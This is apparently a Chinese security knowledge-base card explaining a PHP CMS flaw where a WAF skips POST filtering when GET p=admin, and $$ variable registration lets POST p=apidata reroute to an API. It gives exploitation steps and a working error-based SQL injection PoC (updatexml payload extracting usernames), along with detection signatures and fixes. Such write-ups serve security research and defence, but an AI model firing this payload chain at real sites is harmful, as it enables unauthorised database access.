---
id: web-php-waf-whitelist-get-p-admin-post-unfiltered-variable-overwrite
title: WAF 白名单只判 $_GET['p']!='admin'：伪静态 admin.html 使整段 POST 不过滤，$$ 变量注册再用 POST p=apidata 覆盖路由 $p 直达目标模块
type: scenario
domain: web
path: web/php
technique: waf-get-p-admin-whitelist-post-unfiltered-variable-overwrite
tags:
- php
- waf-bypass
- whitelist
- variable-overwrite
- superglobal
- sqli
- cms
- post-unfiltered
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1431
  verified_at: '2026-12-20T16:09:22+08:00'
  notes: 已对照原文核对（图14/15/16）：WAF 对 $_GET/$_COOKIE 全量 StopAttack、仅当 $_GET['p']!='admin' 时不过滤 $_POST；require common.php 后按 GET→POST 做 $$key=addslashes_yec 注册；index.php 先由 $_GET['p'] 初始化 $p、require global.php 后才 switch($p)；POST /admin.html 体带 p=apidata 覆盖路由后 select username from xxx_user 回显 ~admin~ 与原文一致；伪静态 admin.html 对应 $_GET['p']=admin 系由请求效果推得，卡内已注明；未实测。
url: /docs/web/php/web-php-waf-whitelist-get-p-admin-post-unfiltered-variable-overwrite/
draft: false
kb_aliases:
- $_GET['p']!=admin 跳过 POST 过滤
- p=admin 绕过 WAF
- 白名单变量覆盖绕 WAF
- 先过滤后注册变量
- POST p=apidata 覆盖 $p
- admin.html 伪静态绕过
- POST 不过滤 WAF 绕过
---

## 一句话结论

站点的 WAF 对 GET/COOKIE 全量过滤，对 POST 只在 `$_GET['p'] != 'admin'` 时才过滤；而 `index.php` 的 `$p` 先用 `$_GET['p']` 初始化、`require global.php` 之后才 `switch($p)` 调度，`global.php` 在 WAF 之后按 `$$key = addslashes_yec($value)` 先 GET 后 POST 注册全局变量。于是发伪静态 `POST /admin.html`（让 `$_GET['p']=='admin'`）使 WAF 跳过整段 POST 过滤，POST body 里的 `p=apidata` 再把 `$p` 覆盖成 `apidata`，`switch($p)` 走前台 default 分支 → apidata 模块 → 目标 API 方法，`select ... from` 等 payload 原样到达。

## 原理

- **WAF 的 POST 开关只看 `$_GET['p']`**（global.php 上半段）：
  ```php
  foreach($_GET as $key=>$value){ StopAttack($key,$value,$getfilter); }
  if ($_GET["p"]!='admin'){
      foreach($_POST as $key=>$value){ StopAttack($key,$value,$postfilter); }
  }
  foreach($_COOKIE as $key=>$value){ StopAttack($key,$value,$cookiefilter); }
  ...
  require('./inc/function/common.php');
  if(!empty($_GET)){ foreach($_GET as $key=>$value) $$key = addslashes_yec($value); }
  if(!empty($_POST)){ foreach($_POST as $key=>$value) $$key = addslashes_yec($value); }
  ```
  `StopAttack` 对 `urldecode($StrFiltValue)` 做 `preg_match("/".$ArrFiltReq."/is", ...)`，命中即 `print "网址有误~"; exit();`。当 `$_GET['p']=='admin'` 时整个 POST 循环不执行，POST 里的 `select from` 等关键字不会被 `$postfilter` 检查。`$_GET['p']` 是原始 GET 数组值，不随后面的 `$$` 注册改变。
- **过滤后才做全局变量注册**：WAF 之后才 `require common.php`，再按 GET→POST 顺序 `$$key = addslashes_yec($value)`；GET 先注册、POST 后注册，同名键 POST 的值覆盖 GET 注册出的变量。`addslashes_yec` 只给引号加反斜杠，对无引号的 SQLi payload 无效。
- **路由变量 `$p` 在注册前初始化、注册后才使用**（index.php）：
  ```php
  $p = isset($_GET['p']) ? addslashes($_GET['p']) : '';
  $p = (trim($p)==='') ? 'index' : trim($p);
  require("./inc/function/global.php");
  switch($p){
      case 'admin': include("./inc/function/global_admin".Ext); exit(); break;
      case 'install': require("./install/index".Ext); exit(); break;
      default:
          if(strpos($p,"n-")===0 || $ym_url_path[0] === 'news'){ include("./inc/function/global_news".Ext); }
          else { include("./inc/function/global_page".Ext); }
  }
  ```
  伪静态 `admin.html` 被重写为 `p=admin`：初始化时 `$p='admin'`；`require global.php` 里 WAF 凭 `$_GET['p']=='admin'` 放行 POST；注册循环先把 GET 的 `p=admin` 赋给 `$p`，紧接着 POST 的 `p=apidata` 覆盖 `$p='apidata'`；`switch($p)` 走 default → `global_page` → apidata 模块 → `act` 指定方法的 API 类。
- **为什么能绕**：WAF 判断读的是 `$_GET` 原数组（白名单内），而真正的路由读的是被 `$$` 注册覆盖后的 `$p`（`apidata`）；`act`、`goods_id` 等 POST 参数同样没经过 `$postfilter`，只有 `addslashes_yec`。
- 对照：同一 payload 走 GET（`/apidata.html?...select...from...`）会命中 `StopAttack`，直接返回 `网址有误~` 退出。

## 触发条件

- WAF 对某类参数（此处 POST）的过滤开关取决于 `$_GET` 中的白名单值（如 `$_GET['p']!='admin'` 才过滤），且 GET/COOKIE 与 POST 的过滤规则不同；
- 应用在 WAF 之后用 `$$key`/`extract` 把 GET、POST 注册进全局，且顺序为 GET 后 POST（POST 同名键可覆盖）；
- 入口路由变量先由 `$_GET['p']` 初始化，注册完成后才 `switch/include` 使用；
- 目标模块可以通过前台 default 分支 + `p=<模块>` 访问到（本例 apidata 模块按 `act` 分发 API 方法）；
- 白名单值能通过 URL 重写（伪静态 `admin.html`）或普通 GET 参数拿到。

## 利用步骤

1. 读 WAF 代码，找过滤判断里引用 `$_GET[...]` 的白名单条件：`if ($_GET["p"]!='admin'){ foreach($_POST ...) StopAttack(...); }` → `p=admin` 时 POST 整段不过滤。
2. 读 index.php：`$p` 从 `$_GET['p']` 初始化，`require global.php` 在 `switch($p)` 之前；global.php 里 WAF 之后有 GET→POST 的 `$$key = addslashes_yec($value)` 注册循环。
3. 让 `$_GET['p']` 等于白名单值：站点伪静态把 `admin.html` 重写为 `p=admin`（请求行写 `POST /admin.html`）；不便时也可直接在 GET 里带 `p=admin`。
4. 发 `POST /admin.html`，body 带 `p=apidata&act=goods&goods_id=...&uid=1&access_token=...`（`p=apidata` 覆盖路由 `$p`，其余参数覆盖/注册为全局变量）。
5. `switch($p)` 走 default → `global_page` → apidata 模块 → `act=goods` 的 API 方法，被 WAF 拦的 `select ... from` 等 payload 正常执行。

## PoC

```http
POST /admin.html HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

p=apidata&act=goods&goods_id=122 and updatexml(1,concat(0x7e,(select username from xxx_user),0x7e),1)--&uid=1&access_token=<hardcoded_access_token>

HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
...
SQL语句错误号：XPATH syntax error: '~admin~'
```

对照（走 GET 被 WAF 拦）：

```http
GET /apidata.html?act=goods&goods_id=122+and+updatexml(1,concat(0x7e,(select+username+from+xxx_user),0x7e),1)--&uid=1&access_token=<hardcoded_access_token>

HTTP/1.1 200 OK
网址有误~
```

说明：`<hardcoded_access_token>` 为 API 类内硬编码值；`xxx_user` 为打码的用户表名；仅用于授权测试。

## 变体与关联

- 关联 [[web-generic-sqli-api-hardcoded-access-token-unquoted-goods-id]]：同一漏洞链的 SQLi 部分（硬编码 access_token + 无引号 `goods_id` 拼接），本卡是让它能带 `select from` 过 WAF 的请求侧绕过。
- 关联 [[web-generic-sqli-360webscan-whitelist-url-bypass]]：同样是白名单让 POST 不过滤，但那条是配置层 `webscan_white_url` 按请求行匹配，本卡是 WAF 代码里 `$_GET['p']` 白名单 + 变量注册覆盖路由，机制不同。
- 关联 [[web-php-strpos-eq-zero-false-compare-waf-gate-bypass]]：同为白名单判断缺陷使过滤整体跳过，那条是 `strpos(...)==0` 弱比较。
- 关联 [[web-php-cookie-channel-unfiltered-waf-extract-request-sqli]]：同为 WAF 漏掉一条输入通道（Cookie）。
- 关联 [[web-generic-sqli-variable-overwrite-str-replace-table-addslashes-nul-bypass]]：应用层变量注册覆盖的其它形态。
- 变体：凡「GET 白名单开关 + 过滤之后 GET→POST 变量注册 + 注册后才用路由变量」的入口同构：`act`、`access_token` 等同样能被 POST 参数覆盖；GET 不知伪静态规则时可直接 `?p=admin` 并在 body 里 `p=<目标>`（同名不同来源）；`$$key` 还可覆盖 WAF 之后才用到的任意全局变量。
- 边界：WAF 在变量注册之后执行、或检查 `$_REQUEST`/注册后的 `$p`、或 POST 过滤无条件执行时失效；`addslashes_yec` 仍会作用于 POST 值（对无引号数字位无效，对引号字符串注入会起作用）。

## 检测与防御

- 防御：WAF 对 POST 的过滤不应因单个 GET 参数整体豁免；过滤应在全局变量注册之后、基于最终路由/合并后的输入统一执行；路由控制变量与业务参数隔离，禁止 `$$key`/extract 覆盖路由变量；`p` 只做白名单枚举映射；伪静态重写不要直接产生白名单值。
- 检测：同一请求中 GET 的 `p`（或伪静态路径 `admin.html`）与 POST body 的 `p` 不一致；WAF 日志里白名单路径/参数上出现含 `select`、`updatexml`、`extractvalue` 的 POST body；`admin.html` 等后台路径收到 POST 表单。
- 分析侧：审计时先看 WAF 过滤条件是否引用 `$_GET[...]` 白名单，再看入口路由变量是否在 `$$`/extract 注册前初始化、注册后才使用——两者叠加即形成「白名单内请求、白名单外路由」。
